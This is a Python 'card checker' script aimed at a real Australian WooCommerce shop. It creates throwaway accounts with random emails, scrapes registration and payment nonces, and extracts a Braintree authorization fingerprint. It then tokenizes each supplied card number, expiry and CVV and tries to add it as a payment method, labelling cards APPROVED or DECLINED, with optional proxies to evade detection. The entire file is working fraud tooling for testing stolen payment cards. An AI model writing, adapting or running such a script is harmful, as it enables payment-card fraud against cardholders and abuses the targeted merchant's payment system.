# -*- coding: utf-8 -*-
import requests
import random
import string
import re
import base64
import json
import sys
from bs4 import BeautifulSoup

G = "\033[92m"
R = "\033[91m"
Y = "\033[93m"
W = "\033[97m"

def generate_random_email(length=10):
    chars = string.ascii_lowercase + string.digits
    return ''.join(random.choice(chars) for _ in range(length)) + "@gmail.com"

def check_card(cc_line, proxy=None):
    try:
        parts = cc_line.split('|')
        if len(parts) < 4:
            return {"status": "ERROR", "msg": "Invalid Format"}
        
        cc, month, year, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
        s = requests.session()

        # --- Proxy Integration ---
        if proxy and str(proxy).strip() != "None":
            p_parts = proxy.split(':')
            if len(p_parts) == 4:
                fp = f"{p_parts[2]}:{p_parts[3]}@{p_parts[0]}:{p_parts[1]}"
            else:
                fp = proxy
            s.proxies = {"http": f"http://{fp}", "https": f"http://{fp}"}
        # -------------------------

        headers = {
            'authority': 'www.flagworld.com.au',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'max-age=0',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.flagworld.com.au',
            'referer': 'https://www.flagworld.com.au/my-account/add-payment-method/',
            'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        response = s.get('https://www.flagworld.com.au/my-account/', headers=headers)
        reg_match = re.search(r'name="woocommerce-register-nonce".*?value="([^"]+)"', response.text)
        if not reg_match: return {"status": "ERROR", "msg": "Register Nonce Not Found"}
        reg = reg_match.group(1)

        data = {
            'email': generate_random_email(),
            'billing_phone': '15068596852',
            'billing_company': 'waysss',
            'woocommerce-register-nonce': reg,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'register': 'Register',
        }

        s.post('https://www.flagworld.com.au/my-account/add-payment-method/', headers=headers, data=data)

        headers_get = headers.copy()
        if 'content-type' in headers_get: del headers_get['content-type']

        response = s.get('https://www.flagworld.com.au/my-account/add-payment-method/', headers=headers_get)
        client_match = re.search(r'"client_token_nonce":"([^"]+)"', response.text)
        addn_match = re.search('id="woocommerce-add-payment-method-nonce".*?value="([^"]+)"', response.text)
        
        if not client_match or not addn_match: return {"status": "ERROR", "msg": "Payment Nonces Not Found"}
        client = client_match.group(1)
        addn = addn_match.group(1)

        headers_ajax = {
            'authority': 'www.flagworld.com.au',
            'accept': '*/*',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://www.flagworld.com.au',
            'referer': 'https://www.flagworld.com.au/my-account/add-payment-method/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }

        data_ajax = {
            'action': 'wc_braintree_credit_card_get_client_token',
            'nonce': client,
        }

        response = s.post('https://www.flagworld.com.au/wp-admin/admin-ajax.php', headers=headers_ajax, data=data_ajax)
        encoded_data = response.json().get('data')
        if not encoded_data: return {"status": "ERROR", "msg": "Auth Token Failed"}

        decoded_str = base64.b64decode(encoded_data).decode('utf-8')
        auth = json.loads(decoded_str).get('authorizationFingerprint')

        headers_bt = {
            'authority': 'payments.braintree-api.com',
            'accept': '*/*',
            'authorization': f'Bearer {auth}',
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
        }

        json_data = {
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }',
            'variables': {'input': {'creditCard': {'number': cc, 'expirationMonth': month, 'expirationYear': year, 'cvv': cvv}}},
        }

        response = s.post('https://payments.braintree-api.com/graphql', headers=headers_bt, json=json_data)
        token = response.json().get('data', {}).get('tokenizeCreditCard', {}).get('token')
        if not token: return {"status": "DECLINED", "msg": "Tokenization Failed"}

        data_final = {
            'payment_method': 'braintree_credit_card',
            'wc_braintree_credit_card_payment_nonce': token,
            'woocommerce-add-payment-method-nonce': addn,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }

        response = s.post('https://www.flagworld.com.au/my-account/add-payment-method/', headers=headers, data=data_final)

        soup = BeautifulSoup(response.text, 'html.parser')
        error_message = None

        div = soup.find('div', class_='message-container')
        if div: error_message = div.get_text(strip=True)
        if not error_message:
            span = soup.find('span', class_='message-icon')
            if span: error_message = span.next_sibling.strip() if span.next_sibling else None
        if not error_message:
            ul = soup.find('ul', class_='woocommerce-error')
            if ul: error_message = ul.get_text(strip=True)
        if not error_message:
            success = soup.find('div', class_='woocommerce-message')
            if success: error_message = success.get_text(strip=True)

        if error_message and ('added' in error_message.lower() or 'success' in error_message.lower() or 'payment method' in error_message.lower()):
            return {"status": "APPROVED", "msg": "Card Added Successfully ✅"}
        elif error_message:
            return {"status": "DECLINED", "msg": error_message}
        else:
            return {"status": "APPROVED", "msg": "No error message found (Possible Live)"}

    except Exception as e:
        return {"status": "ERROR", "msg": str(e)}

if __name__ == "__main__":
    if len(sys.argv) > 1:
        cc_arg = sys.argv[1]
        px_arg = sys.argv[2] if len(sys.argv) > 2 else None
        print(json.dumps(check_card(cc_arg, px_arg)))
